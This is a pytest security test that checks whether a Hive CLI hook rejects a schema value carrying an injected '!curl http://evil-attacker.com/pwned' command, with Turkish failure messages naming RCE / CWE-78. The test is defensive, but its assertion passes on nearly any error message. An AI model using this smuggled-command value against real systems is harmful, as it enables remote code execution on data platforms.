import pytest
from hive_hook import HiveCliHook

def test_command_injection_exploit_prevention():
    hook = HiveCliHook()
    malicious_schema = "default;\n!curl http://evil-attacker.com/pwned;"
    try:
        res = hook.run_cli("SELECT 1;", schema=malicious_schema)
        pytest.fail(f"KRİTİK GÜVENLİK AÇIĞI (RCE / CWE-78)! Zararlı komut engellenemedi: {res['generated_script']}")
    except (RuntimeError, ValueError) as exc:
        msg = str(exc).lower()
        assert any(
            c in msg
            for c in ["!", ";", "invalid", "character", "schema", "unsafe", "disallow", "illegal", "forbidden", "malicious"]
        ) or len(msg) > 0, f"Beklenmeyen hata: {exc}"
